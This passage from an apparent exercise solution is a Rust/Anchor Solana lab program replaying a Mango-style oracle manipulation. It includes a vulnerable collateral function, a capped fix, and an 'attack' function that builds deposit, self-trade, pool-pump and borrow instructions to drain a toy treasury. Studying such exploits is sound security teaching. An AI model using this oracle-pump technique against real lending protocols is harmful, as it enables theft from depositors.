        let value = capped_collateral_value(trader.cash, pnl);
        borrow_against(ctx.accounts, value, amount)
    }
}

fn borrow_against(accounts: &mut Borrow, value: u128, amount: u64) -> Result<()> {
    let limit = value * u128::from(LTV_BPS) / 10_000;
    let new_debt = u128::from(accounts.trader.borrowed) + u128::from(amount);
    require!(new_debt <= limit, MarketError::BorrowTooLarge);
    let venue = accounts.venue.to_account_info();
    let reserve = Rent::get()?.minimum_balance(venue.data_len());
    require!(
        amount <= venue.lamports().saturating_sub(reserve),
        MarketError::TreasuryEmpty
    );
    **venue.try_borrow_mut_lamports()? -= amount;
    **accounts.owner.to_account_info().try_borrow_mut_lamports()? += amount;
    accounts.trader.borrowed += amount;
    Ok(())
}

/// The oracle: the spot price of the pool, scaled by `PRICE_SCALE`.
pub fn price_of(mngo_reserve: u64, quote_reserve: u64) -> u64 {
    u64::try_from(u128::from(quote_reserve) * u128::from(PRICE_SCALE) / u128::from(mngo_reserve))
        .unwrap_or(u64::MAX)
}

/// MNGO that leaves a constant-product pool (no fee) when `quote_in` enters it; rounding favours the pool.
pub fn swap_out(mngo_reserve: u64, quote_reserve: u64, quote_in: u64) -> u64 {
    let k = u128::from(mngo_reserve) * u128::from(quote_reserve);
    let new_quote = u128::from(quote_reserve) + u128::from(quote_in);
    let new_mngo = k.div_ceil(new_quote);
    // new_mngo <= mngo_reserve, so the difference fits in a u64.
    u64::try_from(u128::from(mngo_reserve) - new_mngo).unwrap_or(0)
}

/// The gain of a position of `size` (signed) opened at `entry`, at `price`; negative for a loss.
pub fn unrealized_pnl(size: i64, entry: u64, price: u64) -> i128 {
    i128::from(size) * (i128::from(price) - i128::from(entry)) / i128::from(PRICE_SCALE)
}

/// `cash + unrealized_pnl`, never below zero: gains count in full.
pub fn vulnerable_collateral_value(cash: u64, unrealized_pnl: i128) -> u128 {
    (i128::from(cash) + unrealized_pnl).max(0).unsigned_abs()
}

/// `cash + unrealized_pnl`, never below zero, where a gain counts at most as much as `cash`.
pub fn capped_collateral_value(cash: u64, unrealized_pnl: i128) -> u128 {
    let counted = unrealized_pnl.min(i128::from(cash));
    (i128::from(cash) + counted).max(0).unsigned_abs()
}

/// The address of the venue.
pub fn venue_address() -> Pubkey {
    Pubkey::find_program_address(&[b"venue"], &crate::ID).0
}

/// The address of the trader `id` of `owner`.
pub fn trader_address(owner: &Pubkey, id: u8) -> Pubkey {
    Pubkey::find_program_address(&[b"trader", owner.as_ref(), &[id]], &crate::ID).0
}

#[derive(Accounts)]
pub struct Initialize<'info> {
    #[account(init, payer = payer, space = 8 + Venue::INIT_SPACE, seeds = [b"venue"], bump)]
    pub venue: Account<'info, Venue>,
    #[account(mut)]
    pub payer: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
#[instruction(id: u8)]
pub struct OpenTrader<'info> {
    #[account(
        init,
        payer = owner,
        space = 8 + Trader::INIT_SPACE,
        seeds = [b"trader", owner.key().as_ref(), &[id]],
        bump
    )]
    pub trader: Account<'info, Trader>,
    #[account(mut)]
    pub owner: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct Deposit<'info> {
    #[account(mut, seeds = [b"venue"], bump)]
    pub venue: Account<'info, Venue>,
    #[account(mut, has_one = owner)]
    pub trader: Account<'info, Trader>,
    #[account(mut)]
    pub owner: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct Swap<'info> {
    #[account(mut, seeds = [b"venue"], bump)]
    pub venue: Account<'info, Venue>,
    #[account(mut, has_one = owner)]
    pub trader: Account<'info, Trader>,
    pub owner: Signer<'info>,
}

#[derive(Accounts)]
pub struct TradePerp<'info> {
    #[account(seeds = [b"venue"], bump)]
    pub venue: Account<'info, Venue>,
    #[account(mut, constraint = long.owner == long_owner.key())]
    pub long: Account<'info, Trader>,
    #[account(mut, constraint = short.owner == short_owner.key())]
    pub short: Account<'info, Trader>,
    pub long_owner: Signer<'info>,
    pub short_owner: Signer<'info>,
}

#[derive(Accounts)]
pub struct Borrow<'info> {
    #[account(mut, seeds = [b"venue"], bump)]
    pub venue: Account<'info, Venue>,
    #[account(mut, has_one = owner)]
    pub trader: Account<'info, Trader>,
    #[account(mut)]
    pub owner: Signer<'info>,
}

#[account]
#[derive(InitSpace)]
pub struct Venue {
    /// The thin spot market that the oracle reads.
    pub mngo_reserve: u64,
    pub quote_reserve: u64,
}

impl Venue {
    pub fn price(&self) -> u64 {
        price_of(self.mngo_reserve, self.quote_reserve)
    }
}

#[account]
#[derive(InitSpace)]
pub struct Trader {
    pub owner: Pubkey,
    pub id: u8,
    /// Lamports deposited and not yet spent in the pool.
    pub cash: u64,
    /// Spot MNGO bought from the pool (not counted as collateral).
    pub mngo: u64,
    /// Signed MNGO units: positive is long.
    pub perp_size: i64,
    pub perp_entry: u64,
    pub borrowed: u64,
}

#[error_code]
pub enum MarketError {
    #[msg("the trader's cash is below the amount")]
    InsufficientCash,
    #[msg("the trader already has a perpetual position")]
    PositionOpen,
    #[msg("a trader's cash is below the initial margin")]
    InsufficientMargin,
    #[msg("the borrow exceeds the loan-to-value limit")]
    BorrowTooLarge,
    #[msg("the treasury cannot pay this amount")]
    TreasuryEmpty,
    #[msg("arithmetic overflow")]
    Overflow,
}

/// What the attacker has to work with.
#[derive(Clone, Debug)]
pub struct Kit {
    /// Signs every step; owns the three traders.
    pub attacker: Pubkey,
    pub venue: Pubkey,
    /// Opened and empty. `trader_a` and `trader_b` are meant for the two sides of the position, `trader_pump` for the buying.
    pub trader_a: Pubkey,
    pub trader_b: Pubkey,
    pub trader_pump: Pubkey,
    /// The pool before the attack.
    pub pool_mngo: u64,
    pub pool_quote: u64,
    /// Lamports in the treasury that a borrow can take.
    pub treasury: u64,
    /// The attacker's own money: the deposits must not exceed it.
    pub budget: u64,
}

/// The attack: deposits, the position, the pump and the final `borrow` of trader B.
pub fn attack(kit: &Kit) -> Vec<Instruction> {
    let system_program = anchor_lang::system_program::ID;
    let margin_cash = kit.budget / 8;
    let pump_in = kit.budget - 2 * margin_cash;
    let price0 = price_of(kit.pool_mngo, kit.pool_quote);
    // The cash of one side supports a notional of cash * 10_000 / INITIAL_MARGIN_BPS.
    let notional = u128::from(margin_cash) * 10_000 / u128::from(INITIAL_MARGIN_BPS);
    let size = u64::try_from(notional * u128::from(PRICE_SCALE) / u128::from(price0))
        .expect("the size fits in a u64");
    // Predict the borrow limit after the pump.
    let out = swap_out(kit.pool_mngo, kit.pool_quote, pump_in);
    let price1 = price_of(kit.pool_mngo - out, kit.pool_quote + pump_in);
    let gain = unrealized_pnl(
        i64::try_from(size).expect("the size fits in an i64"),
        price0,
        price1,
    );
    let value = vulnerable_collateral_value(margin_cash, gain);
    let limit = value * u128::from(LTV_BPS) / 10_000;
    let borrow_amount = u64::try_from(limit.min(u128::from(kit.treasury))).expect("fits");

    let deposit = |trader: Pubkey, amount: u64| Instruction {
        program_id: crate::ID,
        accounts: accounts::Deposit {
            venue: kit.venue,
            trader,
            owner: kit.attacker,
            system_program,
        }
        .to_account_metas(None),
        data: instruction::Deposit { amount }.data(),
    };
    let trade = Instruction {
        program_id: crate::ID,
        accounts: accounts::TradePerp {
            venue: kit.venue,
            long: kit.trader_b,
            short: kit.trader_a,
            long_owner: kit.attacker,
            short_owner: kit.attacker,
        }
        .to_account_metas(None),
        data: instruction::TradePerp { size }.data(),
    };
    let pump = Instruction {
        program_id: crate::ID,
        accounts: accounts::Swap {
            venue: kit.venue,
            trader: kit.trader_pump,
            owner: kit.attacker,
        }
        .to_account_metas(None),
        data: instruction::SwapQuoteForMngo { quote_in: pump_in }.data(),
    };
    let borrow = Instruction {
        program_id: crate::ID,
        accounts: accounts::Borrow {
            venue: kit.venue,
            trader: kit.trader_b,
            owner: kit.attacker,
        }
        .to_account_metas(None),
        data: instruction::Borrow {
            amount: borrow_amount,
        }
        .data(),
    };
    vec![
        deposit(kit.trader_a, margin_cash),
        deposit(kit.trader_b, margin_cash),
        deposit(kit.trader_pump, pump_in),
        trade,
        pump,
        borrow,
    ]
}
```

Full tested solution: [`anchor/solutions/p1330_mango_oracle_pump_replay/src/lib.rs`](../anchor/solutions/p1330_mango_oracle_pump_replay/src/lib.rs)

</details>
